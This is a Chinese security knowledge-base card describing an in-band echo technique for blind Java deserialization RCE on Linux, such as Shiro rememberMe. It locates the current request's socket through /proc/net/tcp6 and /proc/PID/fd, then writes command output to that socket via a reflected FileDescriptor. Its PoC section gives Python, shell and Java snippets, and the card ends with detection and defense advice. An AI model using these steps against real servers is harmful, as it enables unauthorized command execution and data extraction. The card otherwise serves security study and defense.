---
id: web-java-rce-linux-proc-net-tcp-fd-socket-echo
title: Linux 下 Java 无回显 RCE：控制源端口经 /proc/net/tcp 定位 inode 与 fd，FileOutputStream 直接写回 socket
type: scenario
domain: web
path: web/java/rce
technique: java-linux-source-port-proc-fd-socket-echo
tags:
- java
- rce
- echo
- linux
- file-descriptor
- socket
- proc
- shiro
- deserialization
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1213
  verified_at: '2026-12-14T04:43:46+08:00'
  notes: 已对照原文全文与4张图片核对：控制源端口经proc net tcp6按remote_address取inode、proc PID fd按inode取fd、反射FileDescriptor加FileOutputStream写回socket；图01 shiro回显在HTTP响应前、图02图03 inode与fd红框、图04 ifconfig输出随BadStatusLine异常返回均与正文一致；与Windows fd回显卡互补非同链。PoC未执行
url: /docs/web/java/rce/web-java-rce-linux-proc-net-tcp-fd-socket-echo/
draft: false
kb_aliases:
- Linux Java 回显
- shiro 不出网回显
- /proc/net/tcp 找 fd
- 源端口定位 socket fd
- FileDescriptor 回显
- 低配版通杀回显
---

## 一句话结论

Java 反序列化（如 shiro `rememberMe` + TemplatesImpl）能在目标机执行命令但不出网、无回显时，若攻击者能控制 TCP 请求的源端口，可在目标上用 `/proc/<java_pid>/net/tcp6` 按源端口找到本次连接的 socket inode，再在 `/proc/<java_pid>/fd` 中按 inode 找到 fd 编号，最后反射构造 `FileDescriptor` + `FileOutputStream` 把命令输出直接写入该 socket，实现带内回显——数据出现在 HTTP 响应之前，连接随后被断开。

## 原理

- 不出网回显的本质是把命令输出写回“本次 HTTP 请求正在使用的那条 TCP 连接”。难点在于 Java 进程里同时存在大量 socket fd，必须定位属于当前请求的那一个。
- TCP 连接由四元组唯一确定；攻击者控制客户端源端口后，服务器侧 `/proc/net/tcp`（IPv6 为 `/proc/net/tcp6`）中该连接的 `remote_address` 即“攻击者 IP:源端口”，对应表项第 10 列为 socket 的 inode 号。
- `/proc/<pid>/fd/` 下的符号链接指向 `socket:[<inode>]`，用上一步的 inode 去 grep，即可得到该连接在当前进程中的 fd 编号。
- 写回显：Java 侧反射调用 `FileDescriptor` 的私有 int 构造器得到 fd 对应的 `FileDescriptor` 对象，`new FileOutputStream(fd)` 后 write 命令输出；字节直接进入 socket 发送缓冲区，先于 HTTP 响应写出，客户端能在连接上读到。
- 命令中的 `$PPID`：TemplatesImpl/Runtime.exec 拉起的 `/bin/sh` 的父进程就是 Java 进程，`/proc/$PPID/net/tcp6` 与 `/proc/$PPID/fd` 正是目标 JVM 的视图。
- 为什么叫低配版：它依赖“攻击者可指定源端口”，经 Burp 代理或反向代理后源端口不可控；标准版（java god's eye 思路）通过堆内存直接取本次请求的 socket 对象，不依赖源端口过滤。

## 触发条件

- Linux 上的 Java 应用存在反序列化/命令执行入口且无回显、不出网（典型 shiro rememberMe）；
- 攻击者直连目标，可指定客户端源端口（自定义 HTTPAdapter / raw socket）；
- 目标为 Linux 且 `/proc` 可读（受限容器/权限环境可能不可读）；
- gadget 末端允许执行 `/bin/sh`（如 TemplatesImpl 执行 Java 代码再 exec）。

## 利用步骤

1. 选定固定源端口（如随机数 randNum），用 requests 自定义 HTTPAdapter 设置 `source_address=('', randNum)` 直连目标，携带恶意 `rememberMe` 发起请求。
2. Payload 在目标上执行定位命令：在 `/proc/$PPID/net/tcp6` 中按源端口（`/proc/net/tcp*` 中端口为十六进制表示）过滤非零 inode 行取第 10 列；再在 `/proc/$PPID/fd` 中 grep 该 inode 取 fd 编号。
3. 执行目标命令（如 `ifconfig`/`ls`）并读取输出。
4. 反射构造 `FileDescriptor(int)`，用 `new FileOutputStream(fd)` 把命令输出写回 socket 并关闭。
5. 客户端读取原始输出：数据可能出现在 HTTP 状态行之前，requests 会抛 `BadStatusLine`/`Connection aborted`，但异常信息/原始流中已包含命令输出。
6. 验证：输出内容与命令结果一致；连接被服务端断开、没有完整 HTTP 响应。

## PoC

客户端固定源端口（Python requests）：

```python
class SourcePortAdapter(HTTPAdapter):
    def __init__(self, port, *args, **kwargs):
        self._source_port = port
        super(SourcePortAdapter, self).__init__(*args, **kwargs)
    def init_poolmanager(self, connections, maxsize, block=False):
        self.poolmanager = PoolManager(num_pools=connections, maxsize=maxsize,
                                       block=block, source_address=('', self._source_port))

s = requests.Session()
s.mount(target, SourcePortAdapter(randNum))
resp = s.get(target, cookies={'rememberMe': base64_ciphertext.decode()}, timeout=5, verify=False)
```

目标端定位 fd（shell）：

```sh
a=`cat /proc/$PPID/net/tcp6|awk '{if($10>0)print}'|grep -i <源端口十六进制>|awk '{print $10}'`
b=`ls -l /proc/$PPID/fd|grep $a|awk '{print $9}'`
echo -n $b
```

写回显（TemplatesImpl 末端 Java 代码关键段）：

```java
int num = Integer.valueOf(fdString);            // 上一步得到的 fd 编号
String ret = runAndCapture("/bin/sh", "-c", "ifconfig");
java.lang.reflect.Constructor c = java.io.FileDescriptor.class.getDeclaredConstructor(new Class[]{Integer.TYPE});
c.setAccessible(true);
java.io.FileOutputStream os = new java.io.FileOutputStream(
    (java.io.FileDescriptor) c.newInstance(new Object[]{new Integer(num)}));
os.write(ret.getBytes());
os.close();
```

## 变体与关联

- [[web-java-rce-windows-fd-socket-echo-reflection]]：Windows 对照卡（fd 无稳定定位只能 0–10000 暴力猜，BIO 用 SocketOutputStream、NIO 用 SocketChannelImpl.nd+IOUtil.write）；本卡补上了 Linux 上“如何定位 fd”这一环。
- 标准版（java god's eye）：从堆内存直接取当前请求的 socket 对象，不依赖源端口，可在 Burp/反代场景使用；本卡为低配版实现。
- [[web-java-rce-no-egress-business-api-write-read-echo]]：另一类不出网回显（借业务接口写读命令输出）。
- [[web-java-classloader-deser-templatesimpl-filter-defineclass-echo]]：内存马把结果写回当前响应。
- 变体：IPv4 连接用 `/proc/net/tcp`，IPv6 用 `tcp6`；可让 Java 直接读 `/proc/self/net/tcp*` 与 `/proc/self/fd` 替代 shell；keep-alive 场景需保证本次请求与定位到的连接一致。
- 边界：Burp 代理/反向代理（源端口不可控）、`/proc` 不可读、JDK 高版本对 `FileDescriptor` 私有构造器的反射限制、HTTP/2 多路复用（同一连接多条请求）时链断。

## 检测与防御

- 检测：Java 进程执行读取 `/proc/net/tcp*`、`/proc/*/fd` 的命令；异常反射访问 `java.io.FileDescriptor` 私有构造器/包装 `FileOutputStream`；连接在 HTTP 响应前出现非 HTTP 原始数据并异常断开；进程树出现 `/bin/sh -c cat /proc/...`。
- 防御：修复反序列化入口（升级 shiro、轮换密钥、关闭不必要的 rememberMe）；RASP 拦截 Runtime.exec 与可疑反射链；容器/主机限制 `/proc` 访问与进程信息；对出站与进程行为做审计。
